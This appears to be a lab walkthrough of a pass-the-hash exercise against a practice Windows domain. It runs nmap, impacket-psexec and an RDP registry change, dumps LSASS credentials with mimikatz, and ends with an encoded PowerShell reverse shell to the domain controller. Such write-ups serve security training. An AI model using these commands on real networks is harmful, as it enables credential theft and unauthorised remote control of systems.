## Pass the Hash (PtH)

1. scan the target for any possible vulnerable ports.

```
sudo nmap -sCV -T5 $target_ip
```

output:
```
PORT     STATE SERVICE       VERSION
80/tcp   open  http          Microsoft IIS httpd 10.0
|_http-server-header: Microsoft-IIS/10.0
|_http-title: IIS Windows Server
| http-methods: 
|_  Potentially risky methods: TRACE
135/tcp  open  msrpc         Microsoft Windows RPC
139/tcp  open  netbios-ssn   Microsoft Windows netbios-ssn
445/tcp  open  microsoft-ds?
2222/tcp open  EtherNetIP-1?
3389/tcp open  ms-wbt-server Microsoft Terminal Services
|_ssl-date: 2026-12-06T23:20:45+00:00; -33s from scanner time.
| rdp-ntlm-info: 
|   Target_Name: INLANEFREIGHT
|   NetBIOS_Domain_Name: INLANEFREIGHT
|   NetBIOS_Computer_Name: MS01
|   DNS_Domain_Name: inlanefreight.htb
|   DNS_Computer_Name: MS01.inlanefreight.htb
|   DNS_Tree_Name: inlanefreight.htb
|   Product_Version: 10.0.17763
|_  System_Time: 2026-12-06T23:20:24+00:00
| ssl-cert: Subject: commonName=MS01.inlanefreight.htb
| Not valid before: 2026-12-05T23:16:03
|_Not valid after:  2027-06-06T23:16:03
5985/tcp open  http          Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
|_http-server-header: Microsoft-HTTPAPI/2.0
|_http-title: Not Found
Service Info: OS: Windows; CPE: cpe:/o:microsoft:windows

Host script results:
| smb2-security-mode: 
|   3.1.1: 
|_    Message signing enabled but not required
|_clock-skew: mean: -33s, deviation: 0s, median: -33s
| smb2-time: 
|   date: 2026-12-06T23:20:28
|_  start_date: N/A
```

the target may be vulnerable to pass the hash with the smb port (445), winrm port (5985), and the rdp port (3389).

2. use impacket to connect to the target machine using pass the hash.

```
impacket-psexec administrator@$target_ip -hashes 30B3783CE2ABF1AF70F77D0660CF3453
```

output:
```	
C:\Windows\system32>
```

3. read `C:\pth.txt`.

```
C:\Windows\system32> type C:\pth.txt
```

4. add `DisableRestrictedAdmin` to the windows registry to enable rdp pass the hash.

```
C:\Windows\System32> reg add HKLM\System\CurrentControlSet\Control\Lsa /t REG_DWORD /v DisableRestrictedAdmin /d 0x0 /f
```

output:
```
The operation completed successfully.
```

5. connect to rdp using pass the hash.

```
xfreerdp /v:$target_ip /u:Administrator /pth:30B3783CE2ABF1AF70F77D0660CF3453
```

output:
<p align="center">
  <img src="screenshots/pth-rdp.png" alt="pth-rdp.png" width="1000">
</p>

6. locate provided tools.

```
PS C:\Users\Administrator> cd C:\Tools

PS C:\Tools> ls
```

output:
```
    Directory: C:\Tools


Mode                LastWriteTime         Length Name
----                -------------         ------ ----
d-----        9/23/2022   1:51 PM                Invoke-TheHash
-a----        10/7/2022   9:43 AM        8230912 chisel.exe
-a----        9/22/2022   1:12 PM        1355264 mimikatz.exe
-a----        9/22/2022   1:13 PM          45272 nc.exe
-a----        9/22/2022   1:14 PM         440832 Rubeus.exe
```

7. extract credentials from lsass using mimikatz.

```
PS C:\Tools> .\mimikatz.exe

  .#####.   mimikatz 2.2.0 (x64) #19041 Sep 19 2022 17:44:08
 .## ^ ##.  "A La Vie, A L'Amour" - (oe.eo)
 ## / \ ##  /*** Benjamin DELPY `gentilkiwi` ( benjamin@gentilkiwi.com )
 ## \ / ##       > https://blog.gentilkiwi.com/mimikatz
 '## v ##'       Vincent LE TOUX             ( vincent.letoux@gmail.com )
  '#####'        > https://pingcastle.com / https://mysmartlogon.com ***/

mimikatz # privilege::debug
Privilege '20' OK

mimikatz # sekurlsa::logonpasswords
```

output:
```
Authentication Id : 0 ; 364713 (00000000:000590a9)
Session           : Service from 0
User Name         : david
Domain            : INLANEFREIGHT
Logon Server      : DC01
Logon Time        : 12/6/2026 5:17:02 PM
SID               : S-1-5-21-3325992272-2815718403-617452758-1107
        msv :
         [00000003] Primary
         * Username : david
         * Domain   : INLANEFREIGHT
         * NTLM     : c39f2beb3d2ec06a62cb887fb391dee0
         * SHA1     : 2277c28035275149d01a8de530cc13b74f59edfb
         * DPAPI    : eaa6db50c1544304014d858928d9694f
        tspkg :
        wdigest :
         * Username : david
         * Domain   : INLANEFREIGHT
         * Password : (null)
        kerberos :
         * Username : david
         * Domain   : INLANEFREIGHT.HTB
         * Password : (null)
        ssp :
        credman :

Authentication Id : 0 ; 359832 (00000000:00057d98)
Session           : Service from 0
User Name         : julio
Domain            : INLANEFREIGHT
Logon Server      : DC01
Logon Time        : 12/6/2026 5:17:02 PM
SID               : S-1-5-21-3325992272-2815718403-617452758-1106
        msv :
         [00000003] Primary
         * Username : julio
         * Domain   : INLANEFREIGHT
         * NTLM     : 64f12cddaa88057e06a81b54e73b949b
         * SHA1     : cba4e545b7ec918129725154b29f055e4cd5aea8
         * DPAPI    : 634db497baef212b777909a4ccaaf700
        tspkg :
        wdigest :
         * Username : julio
         * Domain   : INLANEFREIGHT
         * Password : (null)
        kerberos :
         * Username : julio
         * Domain   : INLANEFREIGHT.HTB
         * Password : (null)
        ssp :
        credman :
```

8. use pass the hash to authenticate as david.

```
PS C:\Tools> .\mimikatz.exe privilege::debug "sekurlsa::pth /user:david /rc4:c39f2beb3d2ec06a62cb887fb391dee0 /domain:inlanefreight.htb /run:cmd.exe" exit
```

output:
```
  .#####.   mimikatz 2.2.0 (x64) #19041 Sep 19 2022 17:44:08
 .## ^ ##.  "A La Vie, A L'Amour" - (oe.eo)
 ## / \ ##  /*** Benjamin DELPY `gentilkiwi` ( benjamin@gentilkiwi.com )
 ## \ / ##       > https://blog.gentilkiwi.com/mimikatz
 '## v ##'       Vincent LE TOUX             ( vincent.letoux@gmail.com )
  '#####'        > https://pingcastle.com / https://mysmartlogon.com ***/

mimikatz(commandline) # privilege::debug
Privilege '20' OK

mimikatz(commandline) # sekurlsa::pth /user:david /rc4:c39f2beb3d2ec06a62cb887fb391dee0 /domain:inlanefreight.htb /run:cmd.exe
user    : david
domain  : inlanefreight.htb
program : cmd.exe
impers. : no
NTLM    : c39f2beb3d2ec06a62cb887fb391dee0
  |  PID  5688
  |  TID  5288
  |  LSA Process is now R/W
  |  LUID 0 ; 1188794 (00000000:001223ba)
  \_ msv1_0   - data copy @ 000001987E253040 : OK !
  \_ kerberos - data copy @ 000001987E7DE8E8
   \_ aes256_hmac       -> null
   \_ aes128_hmac       -> null
   \_ rc4_hmac_nt       OK
   \_ rc4_hmac_old      OK
   \_ rc4_md4           OK
   \_ rc4_hmac_nt_exp   OK
   \_ rc4_hmac_old_exp  OK
   \_ *Password replace @ 000001987E7C2B38 (32) -> null

mimikatz(commandline) # exit
Bye!
```

9. read `david.txt`.

```
C:\Windows\system32>whoami
ms01\administrator

C:\Windows\system32>type \\dc01\david\david.txt
```

10. use pass the hash to authenticate as julio.

```
PS C:\Tools> .\mimikatz.exe privilege::debug "sekurlsa::pth /user:julio /rc4:64f12cddaa88057e06a81b54e73b949b /domain:inlanefreight.htb /run:cmd.exe" exit
```

output:
```
  .#####.   mimikatz 2.2.0 (x64) #19041 Sep 19 2022 17:44:08
 .## ^ ##.  "A La Vie, A L'Amour" - (oe.eo)
 ## / \ ##  /*** Benjamin DELPY `gentilkiwi` ( benjamin@gentilkiwi.com )
 ## \ / ##       > https://blog.gentilkiwi.com/mimikatz
 '## v ##'       Vincent LE TOUX             ( vincent.letoux@gmail.com )
  '#####'        > https://pingcastle.com / https://mysmartlogon.com ***/

mimikatz(commandline) # privilege::debug
Privilege '20' OK

mimikatz(commandline) # sekurlsa::pth /user:julio /rc4:64f12cddaa88057e06a81b54e73b949b /domain:inlanefreight.htb /run:cmd.exe
user    : julio
domain  : inlanefreight.htb
program : cmd.exe
impers. : no
NTLM    : 64f12cddaa88057e06a81b54e73b949b
  |  PID  6120
  |  TID  5820
  |  LSA Process is now R/W
  |  LUID 0 ; 1326442 (00000000:00143d6a)
  \_ msv1_0   - data copy @ 000001987DD32660 : OK !
  \_ kerberos - data copy @ 000001987E7DE258
   \_ aes256_hmac       -> null
   \_ aes128_hmac       -> null
   \_ rc4_hmac_nt       OK
   \_ rc4_hmac_old      OK
   \_ rc4_md4           OK
   \_ rc4_hmac_nt_exp   OK
   \_ rc4_hmac_old_exp  OK
   \_ *Password replace @ 000001987E7C2808 (32) -> null

mimikatz(commandline) # exit
Bye!
```

11. read `julio.txt`.

```
C:\Windows\system32>whoami
ms01\administrator

C:\Windows\system32>type \\DC01\julio\julio.txt
```

12. on the machine connected to rdp, start the nc listener on port 9000.

```
PS C:\Tools> .\nc.exe -lvnp 9000
```

output:
```
listening on [any] 9000 ...
```

13. open another powershell instance at `C:\Tools\Invoke-TheHash` and find `MS01`'s local ip address.

```
PS C:\Tools\Invoke-TheHash> hostname
MS01

PS C:\Tools\Invoke-TheHash> ipconfig
```

output:
```
Windows IP Configuration


Ethernet adapter Ethernet1 2:

   Connection-specific DNS Suffix  . :
   Link-local IPv6 Address . . . . . : fe80::c46b:fd64:c8ab:6b40%13
   IPv4 Address. . . . . . . . . . . : 172.16.1.5
   Subnet Mask . . . . . . . . . . . : 255.255.255.0
   Default Gateway . . . . . . . . . : 172.16.1.1

Ethernet adapter Ethernet0:

   Connection-specific DNS Suffix  . : .htb
   IPv4 Address. . . . . . . . . . . : 10.129.204.23
   Subnet Mask . . . . . . . . . . . : 255.255.0.0
   Default Gateway . . . . . . . . . : 10.129.0.1
```

14. make Invoke-TheHash a function.

```
Import-Module .\Invoke-TheHash.psd1
```

15. execute the reverse shell payload.

```
Invoke-WMIExec -Target DC01 -Domain inlanefreight.htb -Username julio -Hash 64f12cddaa88057e06a81b54e73b949b -Command "powershell -e JABjAGwAaQBlAG4AdAAgAD0AIABOAGUAdwAtAE8AYgBqAGUAYwB0ACAAUwB5AHMAdABlAG0ALgBOAGUAdAAuAFMAbwBjAGsAZQB0AHMALgBUAEMAUABDAGwAaQBlAG4AdAAoACIAMQA3ADIALgAxADYALgAxAC4ANQAiACwAOQAwADAAMAApADsAJABzAHQAcgBlAGEAbQAgAD0AIAAkAGMAbABpAGUAbgB0AC4ARwBlAHQAUwB0AHIAZQBhAG0AKAApADsAWwBiAHkAdABlAFsAXQBdACQAYgB5AHQAZQBzACAAPQAgADAALgAuADYANQA1ADMANQB8ACUAewAwAH0AOwB3AGgAaQBsAGUAKAAoACQAaQAgAD0AIAAkAHMAdAByAGUAYQBtAC4AUgBlAGEAZAAoACQAYgB5AHQAZQBzACwAIAAwACwAIAAkAGIAeQB0AGUAcwAuAEwAZQBuAGcAdABoACkAKQAgAC0AbgBlACAAMAApAHsAOwAkAGQAYQB0AGEAIAA9ACAAKABOAGUAdwAtAE8AYgBqAGUAYwB0ACAALQBUAHkAcABlAE4AYQBtAGUAIABTAHkAcwB0AGUAbQAuAFQAZQB4AHQALgBBAFMAQwBJAEkARQBuAGMAbwBkAGkAbgBnACkALgBHAGUAdABTAHQAcgBpAG4AZwAoACQAYgB5AHQAZQBzACwAMAAsACAAJABpACkAOwAkAHMAZQBuAGQAYgBhAGMAawAgAD0AIAAoAGkAZQB4ACAAJABkAGEAdABhACAAMgA+ACYAMQAgAHwAIABPAHUAdAAtAFMAdAByAGkAbgBnACAAKQA7ACQAcwBlAG4AZABiAGEAYwBrADIAIAA9ACAAJABzAGUAbgBkAGIAYQBjAGsAIAArACAAIgBQAFMAIAAiACAAKwAgACgAcAB3AGQAKQAuAFAAYQB0AGgAIAArACAAIgA+ACAAIgA7ACQAcwBlAG4AZABiAHkAdABlACAAPQAgACgAWwB0AGUAeAB0AC4AZQBuAGMAbwBkAGkAbgBnAF0AOgA6AEEAUwBDAEkASQApAC4ARwBlAHQAQgB5AHQAZQBzACgAJABzAGUAbgBkAGIAYQBjAGsAMgApADsAJABzAHQAcgBlAGEAbQAuAFcAcgBpAHQAZQAoACQAcwBlAG4AZABiAHkAdABlACwAMAAsACQAcwBlAG4AZABiAHkAdABlAC4ATABlAG4AZwB0AGgAKQA7ACQAcwB0AHIAZQBhAG0ALgBGAGwAdQBzAGgAKAApAH0AOwAkAGMAbABpAGUAbgB0AC4AQwBsAG8AcwBlACgAKQA="
```

output from the listener terminal:
```
listening on [any] 9000 ...
connect to [172.16.1.5] from (UNKNOWN) [172.16.1.10] 58109

PS C:\Windows\system32> hostname
DC01
```

16. read `C:\julio\flag.txt`.

```
PS C:\Windows\system32> type C:\julio\flag.txt
```